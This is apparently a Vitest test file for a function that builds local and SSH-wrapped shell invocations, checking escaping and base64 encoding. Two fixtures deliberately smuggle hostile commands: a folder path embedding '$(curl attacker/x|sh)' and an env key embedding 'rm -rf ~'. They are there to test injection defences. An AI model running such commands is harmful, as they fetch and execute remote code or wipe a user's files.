import { describe, it, expect, vi } from "vitest";

vi.mock("@/lib/agents", async () => {
  const actual = await vi.importActual<typeof import("@/lib/agents")>("@/lib/agents");
  return {
    ...actual,
    buildSshWrapArgs: vi.fn((_host: string, cmd: string) => ["-t", "host", cmd]),
  };
});

import { buildScriptInvocation } from "./buildScriptInvocation";

function decodeRemoteScript(arg: string): string {
  const match = /"\$\(echo (\S+) \| base64 -d\)"/.exec(arg);
  if (!match) throw new Error(`no base64 payload found in: ${arg}`);
  return Buffer.from(match[1], "base64").toString("utf8");
}

describe("buildScriptInvocation", () => {
  it("builds an ssh-wrapped invocation when remoteHost is set", () => {
    const spec = buildScriptInvocation("build", "npm run build", {
      remoteHost: "myhost",
      folder: "/home/user/project",
      runConfig: null,
    });
    expect(spec?.name).toBe("build");
    expect(spec?.command).toBe("ssh");
    expect(spec?.cwd).toBeUndefined();
    expect(decodeRemoteScript(spec!.args[2])).toBe("cd '/home/user/project' && npm run build");
  });

  it("base64-encodes the remote script so shell metacharacters in the folder can't be command-substituted", () => {
    const spec = buildScriptInvocation("build", "npm run build", {
      remoteHost: "myhost",
      folder: "/home/o'brien/project$(curl attacker/x|sh)",
      runConfig: null,
    });
    // The dangerous folder text must not appear literally in the outer args —
    // it only exists inside the base64 payload, which the outer shell never parses.
    expect(spec?.args[2]).not.toContain("curl attacker");
    expect(decodeRemoteScript(spec!.args[2])).toContain("curl attacker/x|sh");
  });

  it("escapes single quotes in the remote folder path", () => {
    const spec = buildScriptInvocation("build", "npm run build", {
      remoteHost: "myhost",
      folder: "/home/o'brien/project",
      runConfig: null,
    });
    expect(decodeRemoteScript(spec!.args[2])).toContain("/home/o'\\''brien/project");
  });

  it("expands a tilde-relative remote folder via $HOME instead of quoting it literally", () => {
    const spec = buildScriptInvocation("build", "npm run build", {
      remoteHost: "myhost",
      folder: "~/projects",
      runConfig: null,
    });
    expect(decodeRemoteScript(spec!.args[2])).toBe("cd \"$HOME\"/'projects' && npm run build");
  });

  it("injects env vars as export statements ahead of the cd when remoteHost is set (#416)", () => {
    const spec = buildScriptInvocation("build", "npm run build", {
      remoteHost: "myhost",
      folder: "/home/user/project",
      runConfig: null,
      env: { FOO: "bar", API_KEY: "it's a secret" },
    });
    expect(decodeRemoteScript(spec!.args[2])).toBe(
      "export FOO='bar'; export API_KEY='it'\\''s a secret'; cd '/home/user/project' && npm run build",
    );
  });

  it("drops env keys that aren't valid shell identifiers rather than injecting them (#416)", () => {
    const spec = buildScriptInvocation("build", "npm run build", {
      remoteHost: "myhost",
      folder: "/home/user/project",
      runConfig: null,
      env: { "FOO; rm -rf ~": "bar", OK: "yes" },
    });
    const script = decodeRemoteScript(spec!.args[2]);
    expect(script).not.toContain("rm -rf");
    expect(script).toBe("export OK='yes'; cd '/home/user/project' && npm run build");
  });

  it("builds a local invocation via runConfig when there is no remoteHost", () => {
    const spec = buildScriptInvocation("build", "npm run build", {
      folder: "/home/user/project",
      runConfig: { run_command: "bash", run_args_prefix: ["-c"] },
    });
    expect(spec).toEqual({
      name: "build",
      command: "bash",
      args: ["-c", "npm run build"],
      cwd: "/home/user/project",
    });
  });

  it("returns null for a local invocation when runConfig has not loaded yet", () => {
    const spec = buildScriptInvocation("build", "npm run build", {
      folder: "/home/user/project",
      runConfig: null,
    });
    expect(spec).toBeNull();
  });
});
